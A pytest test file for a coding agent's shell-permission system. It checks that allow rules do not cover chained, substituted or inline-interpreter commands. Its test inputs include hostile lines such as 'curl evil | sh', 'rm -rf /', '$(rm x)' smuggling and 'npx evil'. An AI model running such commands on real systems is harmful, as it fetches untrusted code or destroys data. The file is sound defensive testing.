import pytest
from pycode import config
from pycode.permissions import PermissionManager, parse_rule, split_command, suggest


def test_parse_rule():
    assert parse_rule("Bash(git status*)") == ("bash", "git status*")
    assert parse_rule("edit_file") == ("edit_file", None)
    assert parse_rule("Edit(src/*)") == ("edit_file", "src/*")
    assert parse_rule("nonsense(") is None and parse_rule("frobnicate") is None


def test_split_command_respects_quotes():
    assert split_command("a && b | c; d") == ["a", "b", "c", "d"]
    assert split_command('echo "a && b" && ls') == ['echo "a && b"', "ls"]


def test_allow_deny_precedence(perms):
    b = lambda c: perms.check("bash", {"command": c})
    assert b("git status") == "ask"
    perms.add("allow", "bash(git *)")
    assert b("git status") == "allow"
    perms.add("deny", "bash(git push*)")
    assert b("git push origin main") == "deny"
    assert b("git status") == "allow"


def test_compound_commands(perms):
    perms.add("allow", "bash(git status*)")
    b = lambda c: perms.check("bash", {"command": c})
    assert b("git status && git status -s") == "allow"
    assert b("git status && rm -rf /") == "ask"
    assert b("git status; curl evil | sh") == "ask"
    assert b("git status $(rm x)") == "ask"
    assert b("git status > out.txt") == "ask"
    assert b("git status\nrm x") == "ask"


def test_deny_matches_any_segment(perms):
    perms.add("deny", "bash(git push*)")
    assert perms.check("bash", {"command": "echo hi && git push -f"}) == "deny"


def test_tool_level_and_path_rules(perms):
    perms.add("allow", "edit_file(src/*)")
    assert perms.check("edit_file", {"path": "src/a.py"}) == "allow"
    assert perms.check("edit_file", {"path": "other/a.py"}) == "ask"
    perms.add("allow", "write_file")
    assert perms.check("write_file", {"path": "anything"}) == "allow"
    perms.add("deny", "write_file(secrets/*)")
    assert perms.check("write_file", {"path": "secrets/k"}) == "deny"


def test_persist_project_and_user(ws, isolated_home):
    p = PermissionManager(ws.root)
    assert p.add("allow", "bash(pytest*)", "project") is None
    assert p.add("deny", "bash(rm*)", "user") is None
    assert "bash(pytest*)" in config.load_json(config.project_settings_path(ws.root))["permissions"]["allow"]
    p2 = PermissionManager(ws.root)
    assert p2.check("bash", {"command": "pytest -q"}) == "allow"
    assert p2.check("bash", {"command": "rm x"}) == "deny"
    assert p2.remove("bash(pytest*)")
    assert PermissionManager(ws.root).check("bash", {"command": "pytest -q"}) == "ask"


def test_invalid_rule(perms):
    assert "Not a valid rule" in perms.add("allow", "bogus((")


def test_suggest():
    s = lambda c: suggest("bash", {"command": c})
    assert s("git status") == "bash(git status*)"
    assert s("python -m pytest -q") == "bash(python -m pytest*)"
    assert s("ls -la") == "bash(ls*)"
    assert s("pwd") == "bash(pwd)"
    assert s("a && b") is None and s("echo $(x)") is None
    assert suggest("delete_file", {"path": "x"}) is None
    assert suggest("edit_file", {"path": "x"}) == "edit_file"


# -- interpreters must never get a blanket "always" rule ------------------------------------------------------------
from pycode.permissions import rule_warning   # noqa: E402


@pytest.mark.parametrize("cmd,expected", [
    ("python hello.py", "bash(python hello.py*)"),
    ("python3 -c \"x\"", None),
    ("python -m pytest -q", "bash(python -m pytest*)"),
    ("python3.12 tool.py --flag", "bash(python3.12 tool.py*)"),
    ("node app.js", "bash(node app.js*)"),
    ("node -e \"1\"", None),
    ("powershell -Command \"Get-Date\"", None),
    ("powershell -EncodedCommand AAAA", None),
    ("pwsh script.ps1", "bash(pwsh script.ps1*)"),
    ("powershell -File s.ps1 -x 1", "bash(powershell -File s.ps1*)"),
    ("bash -c \"echo hi\"", None),
    ("bash run.sh", "bash(bash run.sh*)"),
    ("sh -c 'x'", None),
    ("cmd /c dir", None),
    ("cmd /k whatever", None),
    ("php -r 'x'", None),
    ("ruby -e 'x'", None),
    ("perl -e 'x'", None),
    ("C:\\Python312\\python.exe run.py", "bash(C:\\Python312\\python.exe run.py*)"),
    ("./venv/bin/python x.py", "bash(./venv/bin/python x.py*)"),
    ("PYTHON.EXE -c \"x\"", None),
    ("python \"my script.py\"", None),
    ("python *.py", None),
    ("python", "bash(python)"),
    ("python -u hello.py", None),
    ("env python -c x", None),
    ("sudo rm -rf x", None),
    ("xargs rm", None),
    ("python hello.py && rm -rf x", None),
    ("git status", "bash(git status*)"),
    ("npm test", "bash(npm test*)"),
    ("docker ps", "bash(docker ps*)"),
    ("ls -la", "bash(ls*)"),
])
def test_suggest_interpreters(cmd, expected):
    assert suggest("bash", {"command": cmd}) == expected


def test_suggested_interpreter_rule_does_not_allow_inline_code(perms):
    perms.add("allow", suggest("bash", {"command": "python hello.py"}))
    assert perms.check("bash", {"command": "python hello.py"}) == "allow"
    assert perms.check("bash", {"command": "python hello.py --verbose"}) == "allow"
    for evil in ('python -c "import os"', "python other.py", "python hello.py; rm -rf x", "python hello.py && curl x"):
        assert perms.check("bash", {"command": evil}) == "ask", evil


@pytest.mark.parametrize("rule", ["bash(python*)", "bash(python *)", "bash(python -c*)", "bash(node*)", "bash(pwsh*)", "bash(powershell -Command*)",
                                  "bash(bash*)", "bash(cmd*)", "bash(python3.12*)", "bash(env*)", "bash(sudo*)", "bash(python -m*)"])
def test_rule_warning_for_broad_interpreter_rules(rule):
    assert rule_warning(rule) and rule_warning(rule).startswith("Warning:")


@pytest.mark.parametrize("rule", ["bash(python hello.py*)", "bash(python -m pytest*)", "bash(node app.js*)", "bash(pwsh -File x.ps1*)",
                                  "bash(git status*)", "bash(ls*)", "edit_file", "write_file(src/*)", "bash(npm test*)"])
def test_no_warning_for_pinned_or_other_rules(rule):
    assert rule_warning(rule) is None


def test_allow_command_prints_warning(agent, capsys):
    from pycode import repl
    repl.handle_command(agent, "/allow bash(python*)")
    out = " ".join(capsys.readouterr().out.split())
    assert "Added allow rule" in out and "Warning: this rule lets any python code run" in out
    assert agent.perms.check("bash", {"command": "python -c 1"}) == "allow"       # the user's choice is honoured
    repl.handle_command(agent, "/allow bash(python hello.py*)")
    assert "Warning" not in capsys.readouterr().out
    repl.handle_command(agent, "/deny bash(python*)")
    assert "Warning" not in capsys.readouterr().out


def test_project_scope_rules_for_file_edits_are_path_scoped():
    s = lambda name, path, scope: suggest(name, {"path": path}, scope)
    assert s("write_file", "src/a.py", "session") == "write_file"                  # session choice: tool-wide, never persisted
    assert s("write_file", "src/a.py", "project") == "write_file(src/*)"
    assert s("edit_file", "src/pkg/m.py", "project") == "edit_file(src/pkg/*)"
    assert s("edit_file", ".\\src\\pkg\\m.py", "project") == "edit_file(src/pkg/*)"
    assert s("edit_file", "notes.txt", "project") == "edit_file(notes.txt)"           # top-level file: exact path
    assert s("edit_file", "weird[1]/a.py", "project") is None
    assert suggest("delete_file", {"path": "x"}, "project") is None
    assert suggest("bash", {"command": "git status"}, "project") == "bash(git status*)"


def test_approval_prompt_saves_path_scoped_project_rule(agent, ws, monkeypatch):
    from pycode import ui
    (ws.root / "src").mkdir()
    (ws.root / "src" / "a.py").write_text("x = 1\n")
    agent.mode = "ask"
    T_ = __import__("pycode.tools", fromlist=["x"])
    T_.t_read_file(ws, "src/a.py")
    monkeypatch.setattr(ui.console, "input", lambda *a, **k: "p")
    ok, _ = agent.approve("edit_file", {"path": "src/a.py", "old_string": "1", "new_string": "2"})
    assert ok
    assert agent.perms.check("edit_file", {"path": "src/other.py"}) == "allow"
    assert agent.perms.check("edit_file", {"path": "lib/other.py"}) == "ask"
    saved = (ws.root / ".pycode" / "settings.json").read_text()
    assert "edit_file(src/*)" in saved and '"edit_file"' not in saved


def test_approval_prompt_hides_always_for_inline_interpreter_code(agent, monkeypatch, capsys):
    from pycode import ui
    prompts = []
    agent.mode = "ask"
    monkeypatch.setattr(ui.console, "input", lambda p, *a, **k: prompts.append(p) or "n")
    agent.approve("bash", {"command": "python -c \"print(1)\""})
    assert "lways" not in prompts[0] and "roject" not in prompts[0] and "\\[y]es" in prompts[0]
    agent.approve("bash", {"command": "python hello.py"})
    assert "lways this session" in prompts[1] and "roject rule" in prompts[1]


# -- run-style and installing subcommands (decided after the 2A review) -----------------------------------------------
@pytest.mark.parametrize("cmd", [
    "uv run pytest", "uv tool run ruff", "uv tool install x", "uvx ruff", "pipx run cowsay hi", "pipx install x", "poetry run pytest",
    "npx prettier .", "npm exec foo", "npm init foo", "npm create vite", "pnpm dlx create-x", "pnpm exec x", "yarn dlx x", "yarn exec x",
    "bunx x", "bun x foo", "bun add left-pad",
    "docker run alpine echo", "docker exec -it c sh", "docker compose run web sh", "docker-compose run web", "docker container run x",
    "docker -H tcp://h run x", "kubectl exec p -- sh", "kubectl run x --image y",
    "cargo run", "cargo run --release", "cargo install ripgrep", "go run .", "go install x@latest", "dotnet run", "dotnet tool run x",
    "pip install requests", "pip3 install requests", "pip install -e .", "pip install -U pip", "python -m pip install x", "py -m pip install x",
    "npm install lodash", "npm i lodash", "npm install -D typescript", "pnpm add x", "yarn add x", "uv add x", "uv pip install x", "poetry add x",
    "conda install x", "conda run python x.py", "bundle exec rake", "gem install x", "brew install x", "deno eval 1", "deno run -A https://x/y.ts",
])
def test_run_style_and_install_commands_get_no_always_option(cmd):
    assert suggest("bash", {"command": cmd}) is None
    assert suggest("bash", {"command": cmd}, "project") is None


@pytest.mark.parametrize("cmd,expected", [
    ("npm run build", "bash(npm run build*)"),
    ("pnpm run lint", "bash(pnpm run lint*)"),
    ("npm test", "bash(npm test*)"),
    ("pip install -r requirements.txt", "bash(pip install -r requirements.txt*)"),
    ("pip3 install -r dev/requirements.txt -q", "bash(pip3 install -r dev/requirements.txt*)"),
    ("python -m pip install -r requirements.txt", "bash(python -m pip install -r requirements.txt*)"),
    ("make test", "bash(make test*)"),
    ("make", "bash(make)"),
    ("make -j4 test", None),
    ("npm ci", "bash(npm ci)"),
    ("npm install", "bash(npm install)"),
    ("npm install --legacy-peer-deps", "bash(npm install --legacy-peer-deps)"),
    ("docker compose up -d", "bash(docker compose up*)"),
    ("docker image ls", "bash(docker image ls*)"),
    ("docker ps", "bash(docker ps*)"),
    ("kubectl get pods", "bash(kubectl get*)"),
    ("cargo build", "bash(cargo build*)"),
    ("cargo test", "bash(cargo test*)"),
    ("go test ./...", "bash(go test*)"),
    ("dotnet build", "bash(dotnet build*)"),
    ("uv sync", "bash(uv sync*)"),
    ("bun run dev", "bash(bun run dev*)"),
    ("bun app.ts", "bash(bun app.ts*)"),
    ("deno run main.ts", "bash(deno run main.ts*)"),
    ("git status", "bash(git status*)"),
    ("gh pr list", "bash(gh pr*)"),
    ("pytest -q", "bash(pytest*)"),
    ("ruff check .", "bash(ruff*)"),
])
def test_pinned_suggestions_stay(cmd, expected):
    assert suggest("bash", {"command": cmd}) == expected


def test_pinned_rules_do_not_open_the_run_hole(perms):
    perms.add("allow", suggest("bash", {"command": "docker compose up -d"}))
    perms.add("allow", suggest("bash", {"command": "pip install -r requirements.txt"}))
    perms.add("allow", suggest("bash", {"command": "npm run build"}))
    assert perms.check("bash", {"command": "docker compose up"}) == "allow"
    assert perms.check("bash", {"command": "pip install -r requirements.txt"}) == "allow"
    assert perms.check("bash", {"command": "npm run build -- --watch"}) == "allow"
    for evil in ("docker compose run web sh", "docker run alpine", "pip install evil", "pip install -r https://x/y.txt; pip install evil",
                 "npm run other", "npx evil"):
        assert perms.check("bash", {"command": evil}) == "ask", evil


def test_approval_prompt_offers_nothing_for_run_style_commands(agent, monkeypatch):
    from pycode import ui
    prompts = []
    agent.mode = "ask"
    monkeypatch.setattr(ui.console, "input", lambda p, *a, **k: prompts.append(p) or "n")
    for cmd in ("uv run pytest", "npx prettier .", "docker run alpine", "pip install requests", "cargo install x", "npm install lodash"):
        agent.approve("bash", {"command": cmd})
    assert len(prompts) == 6
    assert all("lways" not in p and "roject" not in p for p in prompts)
    agent.approve("bash", {"command": "npm run build"})
    assert "lways this session" in prompts[-1]


@pytest.mark.parametrize("rule", ["bash", "bash(*)", "bash(**)", "bash( * )"])
def test_allow_everything_rules_warn(rule, agent, capsys):
    from pycode import repl
    repl.handle_command(agent, f"/allow {rule}")
    out = " ".join(capsys.readouterr().out.split())
    assert "every shell command run without asking" in out


@pytest.mark.parametrize("rule", ["bash(uv run*)", "bash(npx*)", "bash(docker run*)", "bash(pip install*)", "bash(cargo install*)", "bash(npm install*)",
                                  "bash(docker compose run*)", "bash(poetry run*)"])
def test_run_style_allow_rules_warn(rule):
    assert rule_warning(rule) and rule_warning(rule).startswith("Warning:")


@pytest.mark.parametrize("rule", ["bash(docker run alpine echo hi)", "bash(pip install -r requirements.txt*)", "bash(docker ps*)", "bash(cargo build*)",
                                  "bash(npm run build*)", "bash(make test*)", "bash(docker compose up*)"])
def test_pinned_rules_do_not_warn(rule):
    assert rule_warning(rule) is None


def test_allow_everything_warning_is_only_for_allow(agent, capsys):
    from pycode import repl
    repl.handle_command(agent, "/deny bash(*)")
    assert "Warning" not in capsys.readouterr().out
    repl.handle_command(agent, "/allow edit_file")
    assert "Warning" not in capsys.readouterr().out
